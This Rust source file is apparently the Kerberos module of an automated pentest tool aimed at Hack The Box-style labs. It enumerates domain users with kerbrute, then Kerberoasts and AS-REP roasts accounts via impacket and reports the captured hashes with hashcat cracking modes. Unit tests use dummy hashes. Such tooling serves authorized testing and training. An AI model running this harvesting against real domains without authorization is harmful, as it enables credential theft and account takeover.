use std::path::Path;

use anyhow::Result;
use colored::Colorize;

use crate::config::{Creds, ScanConfig, Secret, find_wordlist_or_warn};
use crate::report::Report;
use crate::runner;

/// "$krb5asrep$23$alice@HTB.LOCAL:…" / "$krb5tgs$23$*svc$HTB.LOCAL$spn*$…" -> account.
fn roast_account(hash: &str) -> &str {
    let body = hash.splitn(4, '$').nth(3).unwrap_or(hash);
    body.trim_start_matches('*')
        .split(['$', ':', '@'])
        .next()
        .unwrap_or(hash)
}

async fn record_roast_hashes(
    output: &str,
    outfile: &Path,
    marker: &str,
    label: &str,
    hashcat_mode: u32,
    report: &Report,
) {
    let disk = tokio::fs::read_to_string(outfile).await.unwrap_or_default();
    let mut seen = std::collections::HashSet::new();
    let hashes: Vec<&str> = disk
        .lines()
        .chain(output.lines())
        .map(str::trim)
        .filter(|line| line.contains(marker))
        .filter(|line| seen.insert(*line))
        .collect();
    if hashes.is_empty() {
        return;
    }
    println!(
        "{} {label}: {} hash(es) -- crack with hashcat -m {hashcat_mode}",
        "[+]".green(),
        hashes.len()
    );
    report
        .add_service(
            "kerberos",
            &format!(
                "  {label} hashes ({}) -- hashcat -m {hashcat_mode}:",
                hashes.len()
            ),
        )
        .await;
    for hash in hashes {
        report.add_service("kerberos", &format!("    {hash}")).await;
        report
            .add_vuln(&format!(
                "Kerberos: {label} -- {} (hash: {})",
                roast_account(hash),
                outfile.display()
            ))
            .await;
    }
    report
        .add_service("kerberos", &format!("  (saved: {})", outfile.display()))
        .await;
}

#[allow(clippy::too_many_arguments)]
async fn run_authenticated_roast(
    primary: &str,
    legacy: &str,
    args: Vec<String>,
    outfile: &Path,
    marker: &str,
    label: &str,
    hashcat_mode: u32,
    report: &Report,
) {
    let bin = if runner::command_exists(primary).await {
        primary
    } else if runner::command_exists(legacy).await {
        legacy
    } else {
        report
            .add_service(
                "kerberos",
                &format!("  ({primary} not installed -- skipping {label})"),
            )
            .await;
        return;
    };
    let arg_refs: Vec<&str> = args.iter().map(String::as_str).collect();
    match runner::run_cmd_timeout(bin, &arg_refs, 180).await {
        Ok(output) => {
            record_roast_hashes(&output, outfile, marker, label, hashcat_mode, report).await;
        }
        Err(e) => report.add_error("KERBEROS", &format!("{label}: {e}")).await,
    }
}

async fn authenticated_roasting(
    ip: &str,
    domain: &str,
    creds: &Creds,
    raw_dir: &Path,
    report: &Report,
) {
    let (target, secret_args) = match &creds.secret {
        Secret::Password(password) => (format!("{domain}/{}:{password}", creds.user), Vec::new()),
        Secret::NtHash(hash) => (
            format!("{domain}/{}", creds.user),
            vec!["-hashes".to_string(), format!(":{hash}")],
        ),
    };

    let kerberoast_file = raw_dir.join("kerberoast.txt");
    let mut args = vec![target.clone(), "-dc-ip".to_string(), ip.to_string()];
    args.extend(secret_args.clone());
    args.extend([
        "-request".to_string(),
        "-outputfile".to_string(),
        kerberoast_file.to_string_lossy().to_string(),
    ]);
    run_authenticated_roast(
        "impacket-GetUserSPNs",
        "GetUserSPNs.py",
        args,
        &kerberoast_file,
        "$krb5tgs$",
        "Kerberoast",
        13100,
        report,
    )
    .await;

    let asrep_file = raw_dir.join("asrep-authenticated.txt");
    let mut args = vec![target, "-dc-ip".to_string(), ip.to_string()];
    args.extend(secret_args);
    args.extend([
        "-request".to_string(),
        "-format".to_string(),
        "hashcat".to_string(),
        "-outputfile".to_string(),
        asrep_file.to_string_lossy().to_string(),
    ]);
    run_authenticated_roast(
        "impacket-GetNPUsers",
        "GetNPUsers.py",
        args,
        &asrep_file,
        "$krb5asrep$",
        "authenticated AS-REP roast",
        18200,
        report,
    )
    .await;
}

/// Run kerbrute userenum against the DC, then AS-REP roast whoever it finds.
pub async fn enumerate(
    ip: &str,
    hostname: &str,
    domain: Option<&str>,
    user_pool: &[String],
    scan_cfg: &ScanConfig,
    raw_dir: &Path,
    report: &Report,
) -> Result<()> {
    report.section("KERBEROS").await;

    // Explicit/LDAP/Nmap domain first; the full box hostname is the final guess,
    // never the bare "htb" TLD.
    let kerb_domain = scan_cfg
        .creds
        .as_ref()
        .and_then(|creds| creds.domain.as_deref())
        .or(domain)
        .unwrap_or(hostname);
    if let Some(creds) = &scan_cfg.creds {
        authenticated_roasting(ip, kerb_domain, creds, raw_dir, report).await;
    }

    let mut users = user_pool.to_vec();
    let kerbrute = scan_cfg.tool("kerbrute");
    if !runner::command_exists(&kerbrute).await {
        println!(
            "{} kerbrute not found -- skipping Kerberos user enum",
            "[!]".yellow()
        );
        report
            .add_service("kerberos", "  (kerbrute not installed -- install: go install github.com/ropnop/kerbrute@latest)")
            .await;
    } else if let Some(wl) =
        find_wordlist_or_warn(&scan_cfg.wordlists.usernames, "kerberos usernames")
    {
        println!("{} kerbrute userenum...", "[*]".cyan());
        // The default names.txt finishes inside the 10-minute floor; huge lists
        // such as xato-net-10-million structurally cannot.
        match runner::run_cmd_timeout(
            &kerbrute,
            &["userenum", "-d", kerb_domain, "--dc", ip, &wl],
            runner::default_timeout().max(600),
        )
        .await
        {
            Ok(output) => {
                let valid_lines: Vec<&str> =
                    output.lines().filter(|l| l.contains("VALID")).collect();
                if valid_lines.is_empty() {
                    println!("{} No valid users found", "[!]".yellow());
                    report.add_service("kerberos", "  (no valid users)").await;
                } else {
                    println!("{} Valid users found!", "[+]".green());
                    for line in &valid_lines {
                        println!("{}", line.green().bold());
                    }
                    report
                        .add_service("kerberos", &valid_lines.join("\n"))
                        .await;
                    for user in parse_kerbrute_users(&output) {
                        report.add_user(&user).await;
                        if !users.contains(&user) {
                            users.push(user);
                        }
                    }
                }
            }
            Err(e) => {
                report
                    .add_error("KERBEROS", &format!("kerbrute: {e}"))
                    .await
            }
        }
    }

    // Roast the combined LDAP/SMB/RPC/Kerberos pool even when kerbrute found none.
    if !users.is_empty() {
        let bin = if runner::command_exists("impacket-GetNPUsers").await {
            Some("impacket-GetNPUsers".to_string())
        } else if runner::command_exists("GetNPUsers.py").await {
            Some("GetNPUsers.py".to_string())
        } else {
            None
        };
        if let Some(bin) = bin {
            asrep_roast(&bin, kerb_domain, ip, &users, raw_dir, report).await;
        } else {
            println!(
                "{} impacket-GetNPUsers not found -- skipping AS-REP roasting",
                "[!]".yellow()
            );
            report
                .add_service(
                    "kerberos",
                    "  (impacket-GetNPUsers not installed -- skipping AS-REP roasting)",
                )
                .await;
        }
    }
    Ok(())
}

/// Extract usernames from kerbrute `userenum` output. kerbrute prints
/// `[+] VALID USERNAME:  user@domain`; GetNPUsers wants the bare
/// sAMAccountName, so any realm suffix is stripped.
fn parse_kerbrute_users(output: &str) -> Vec<String> {
    let mut users: Vec<String> = Vec::new();
    for line in output.lines() {
        if !line.contains("VALID") {
            continue;
        }
        // the account is the last whitespace-separated token on the line
        if let Some(tok) = line.split_whitespace().next_back() {
            let user = tok.split('@').next().unwrap_or(tok).trim();
            if !user.is_empty() && !users.contains(&user.to_string()) {
                users.push(user.to_string());
            }
        }
    }
    users
}

/// AS-REP roast the discovered users via impacket-GetNPUsers (unauthenticated).
/// Best-effort: a failure is recorded, never propagated.
async fn asrep_roast(
    bin: &str,
    domain: &str,
    ip: &str,
    users: &[String],
    raw_dir: &Path,
    report: &Report,
) {
    let userfile = raw_dir.join("kerb-users.txt");
    if let Err(e) = tokio::fs::write(&userfile, users.join("\n") + "\n").await {
        report
            .add_error(
                "KERBEROS",
                &format!("could not write {}: {e}", userfile.display()),
            )
            .await;
        return;
    }
    let outfile = raw_dir.join("asrep.txt");
    let userfile_s = userfile.to_string_lossy().to_string();
    let outfile_s = outfile.to_string_lossy().to_string();
    let target = format!("{domain}/");

    println!(
        "{} AS-REP roasting {} user(s) (no creds needed)...",
        "[*]".cyan(),
        users.len()
    );
    let output = match runner::run_cmd_timeout(
        bin,
        &[
            &target,
            "-no-pass",
            "-usersfile",
            &userfile_s,
            "-dc-ip",
            ip,
            "-format",
            "hashcat",
            "-outputfile",
            &outfile_s,
        ],
        120,
    )
    .await
    {
        Ok(o) => o,
        Err(e) => {
            println!("{} AS-REP roast failed: {e}", "[!]".yellow());
            report.add_error("KERBEROS", &e.to_string()).await;
            return;
        }
    };

    // the hashes are written to -outputfile; stdout usually echoes them too
    let disk = tokio::fs::read_to_string(&outfile)
        .await
        .unwrap_or_default();
    let mut seen = std::collections::HashSet::new();
    let hashes: Vec<&str> = disk
        .lines()
        .chain(output.lines())
        .map(str::trim)
        .filter(|l| l.contains("$krb5asrep$"))
        .filter(|l| seen.insert(*l))
        .collect();

    if hashes.is_empty() {
        println!(
            "{} No AS-REP-roastable accounts (all require pre-auth)",
            "[!]".yellow()
        );
        report
            .add_service("kerberos", "  (no AS-REP-roastable accounts)")
            .await;
        return;
    }

    println!(
        "{} {} AS-REP hash(es) captured -- crack with hashcat -m 18200",
        "[+]".green(),
        hashes.len()
    );
    report
        .add_service(
            "kerberos",
            &format!(
                "  AS-REP hashes ({}) -- crack with `hashcat -m 18200`:",
                hashes.len()
            ),
        )
        .await;
    for h in &hashes {
        report.add_service("kerberos", &format!("    {h}")).await;
        report
            .add_vuln(&format!(
                "Kerberos: AS-REP roastable account -- {} (hash: {})",
                roast_account(h),
                outfile.display()
            ))
            .await;
    }
    report
        .add_service("kerberos", &format!("  (saved: {})", outfile.display()))
        .await;
}

#[cfg(test)]
mod tests {
    use super::{parse_kerbrute_users, record_roast_hashes};

    #[tokio::test]
    async fn roast_findings_contain_account_and_path_not_full_hash() {
        let dir = std::env::temp_dir().join(format!("pwnbox_roast_finding_{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let outfile = dir.join("asrep.txt");
        let hash = "$krb5asrep$23$alice@HTB.LOCAL:0123456789abcdef";
        let report = crate::report::Report::new();

        record_roast_hashes(
            hash,
            &outfile,
            "$krb5asrep$",
            "AS-REP roast",
            18200,
            &report,
        )
        .await;

        let findings = report.vulnerabilities().await;
        assert_eq!(
            findings,
            vec![format!(
                "Kerberos: AS-REP roast -- alice (hash: {})",
                outfile.display()
            )]
        );
        assert!(!findings[0].contains("0123456789abcdef"));
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[tokio::test]
    async fn unauthenticated_asrep_finding_omits_full_hash() {
        use std::os::unix::fs::PermissionsExt;

        let dir = std::env::temp_dir().join(format!("pwnbox_asrep_finding_{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let bin = dir.join("impacket-GetNPUsers");
        std::fs::write(
            &bin,
            "#!/bin/sh\nprintf '$krb5asrep$23$alice@HTB.LOCAL:supersecret\\n'\n",
        )
        .unwrap();
        std::fs::set_permissions(&bin, std::fs::Permissions::from_mode(0o700)).unwrap();
        let report = crate::report::Report::new();

        super::asrep_roast(
            bin.to_str().unwrap(),
            "HTB.LOCAL",
            "192.0.2.1",
            &["alice".to_string()],
            &dir,
            &report,
        )
        .await;

        let findings = report.vulnerabilities().await;
        assert_eq!(findings.len(), 1);
        assert!(findings[0].contains("alice"));
        assert!(findings[0].contains("asrep.txt"));
        assert!(!findings[0].contains("supersecret"));
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn extracts_users_and_strips_realm() {
        let out = "\
2026/09/04 12:00:00 >  [+] VALID USERNAME:\t administrator@htb.local
2026/09/04 12:00:01 >  [+] VALID USERNAME:\t svc-web@htb.local
2026/09/04 12:00:02 >  [!] some noise line without the keyword
2026/09/04 12:00:03 >  [+] VALID USERNAME:\t administrator@htb.local
";
        let users = parse_kerbrute_users(out);
        assert_eq!(
            users,
            vec!["administrator".to_string(), "svc-web".to_string()]
        );
    }

    #[test]
    fn handles_bare_usernames_without_realm() {
        let users = parse_kerbrute_users("[+] VALID USERNAME: bob\n");
        assert_eq!(users, vec!["bob".to_string()]);
    }
}
